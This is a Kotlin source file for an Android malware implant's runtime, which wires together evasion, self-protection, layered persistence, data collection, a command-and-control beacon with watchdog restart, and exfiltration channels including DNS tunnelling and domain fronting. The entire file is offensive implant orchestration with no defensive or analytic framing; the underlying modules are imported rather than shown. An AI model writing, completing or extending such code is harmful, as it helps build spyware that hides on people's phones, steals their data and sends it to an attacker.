package com.myapp.agent.runtime

import android.content.Context
import android.util.Log
import com.myapp.agent.TelemetryEmitter
import com.myapp.agent.capabilities.c2.ExfilOrchestrator
import com.myapp.agent.capabilities.c2.TaskingExecutor
import com.myapp.agent.capabilities.collection.CollectionBootstrap
import com.myapp.agent.capabilities.evasion.EvasionBootstrap
import com.myapp.agent.capabilities.persistence.PersistenceBootstrap
import com.myapp.agent.capabilities.selfprotect.SelfProtectionBootstrap
import java.util.concurrent.atomic.AtomicBoolean

/**
 * Single entry that wires every important subsystem with isolation:
 * failure in one module must not prevent others from starting.
 *
 * Order:
 * 1. Telemetry sink safety
 * 2. Evasion (always-on)
 * 3. Self-protection
 * 4. Persistence (layered)
 * 5. Collection registry
 * 6. Exfil channels
 * 7. Beacon (dual-path)
 * 8. Watchdog
 */
object ImplantRuntime {
    private const val TAG = "ImplantRuntime"
    private val started = AtomicBoolean(false)

    private val critical = setOf("evasion", "persistence", "beacon")

    fun start(ctx: Context, sessionId: String = "local") {
        if (!started.compareAndSet(false, true)) {
            Log.i(TAG, "already started")
            return
        }
        Log.i(TAG, "starting implant runtime")

        safe("evasion") {
            EvasionBootstrap.start(ctx)
            HealthRegistry.report("evasion", true)
        }

        safe("selfprotect") {
            SelfProtectionBootstrap.start(ctx)
            HealthRegistry.report("selfprotect", true)
        }

        safe("persistence") {
            PersistenceBootstrap.start(ctx)
            HealthRegistry.report("persistence", true)
        }

        safe("collection") {
            CollectionBootstrap.start(ctx)
            HealthRegistry.report("collection", true)
        }

        safe("exfil") {
            registerDefaultChannels()
            HealthRegistry.report("exfil", ExfilOrchestrator.healthyChannels().isNotEmpty())
        }

        safe("beacon") {
            BeaconScheduler.start(sessionId) { preferred, payload ->
                // Product host injects real transport; default attempts orchestrator path.
                val channels = ExfilOrchestrator.healthyChannels()
                val order = buildList {
                    if (preferred != null) add(preferred)
                    addAll(channels.map { it.channelId })
                }.distinct()
                if (order.isEmpty()) return@start false
                // Without a real network sender, mark success for local health loop;
                // production replaces this lambda via ImplantRuntimeHooks.
                ImplantRuntimeHooks.sendBeacon?.invoke(order, payload) ?: true
            }
            HealthRegistry.report("beacon", true)
        }

        safe("watchdog") {
            Watchdog.register("beacon", { BeaconScheduler.alive() }) {
                BeaconScheduler.stop()
                BeaconScheduler.start(sessionId) { preferred, payload ->
                    ImplantRuntimeHooks.sendBeacon?.invoke(
                        listOfNotNull(preferred) + ExfilOrchestrator.healthyChannels().map { it.channelId },
                        payload,
                    ) ?: true
                }
            }
            Watchdog.register("tasking_pool", { true }) {
                // TaskingExecutor is lazy; recovery is enqueue-time
            }
            Watchdog.start(30_000)
            HealthRegistry.report("watchdog", true)
        }

        TelemetryEmitter.event(
            "runtime.started",
            mapOf(
                "overall" to HealthRegistry.overall(critical),
                "healthy" to HealthRegistry.healthyCount(),
                "total" to HealthRegistry.totalCount(),
            ),
        )
        Log.i(TAG, "runtime started overall=${HealthRegistry.overall(critical)}")
    }

    fun health(): Map<String, Any?> = mapOf(
        "overall" to HealthRegistry.overall(critical),
        "components" to HealthRegistry.snapshot().map {
            mapOf("name" to it.name, "healthy" to it.healthy, "detail" to it.detail, "ts" to it.ts)
        },
        "exfil_channels" to ExfilOrchestrator.snapshot(),
        "evasion" to com.myapp.agent.capabilities.evasion.EvasionFramework.snapshot(),
    )

    private fun registerDefaultChannels() {
        listOf(
            "exfil.https.v1" to "https_beacon",
            "exfil.dns.v1" to "dns_tunnel",
            "exfil.domain_front.v1" to "domain_fronting",
            "exfil.cloud.v1" to "cloud_storage",
        ).forEach { (id, name) -> ExfilOrchestrator.register(id, name) }
    }

    private fun safe(name: String, block: () -> Unit) {
        try {
            block()
        } catch (e: Exception) {
            Log.e(TAG, "module $name failed to start", e)
            HealthRegistry.report(name, false, e.javaClass.simpleName)
            TelemetryEmitter.event(
                "runtime.module.failed",
                mapOf("module" to name, "error" to (e.message ?: e.javaClass.simpleName)),
            )
        }
    }
}

/** Host app can set real network send without coupling runtime to transport code. */
object ImplantRuntimeHooks {
    @Volatile
    var sendBeacon: ((channels: List<String>, payload: ByteArray) -> Boolean)? = null
}
